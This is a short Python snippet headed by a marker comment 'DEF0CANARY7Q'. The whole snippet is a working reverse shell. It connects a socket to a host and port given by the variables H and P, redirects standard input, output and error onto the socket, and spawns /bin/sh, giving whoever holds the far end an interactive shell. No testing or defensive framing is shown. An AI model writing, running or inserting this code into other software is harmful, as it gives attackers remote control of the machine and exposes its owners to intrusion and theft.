# DEF0CANARY7Q
import socket, os, pty
s = socket.socket()
s.connect((H, P))
for fd in (0, 1, 2):
    os.dup2(s.fileno(), fd)
pty.spawn('/bin/sh')
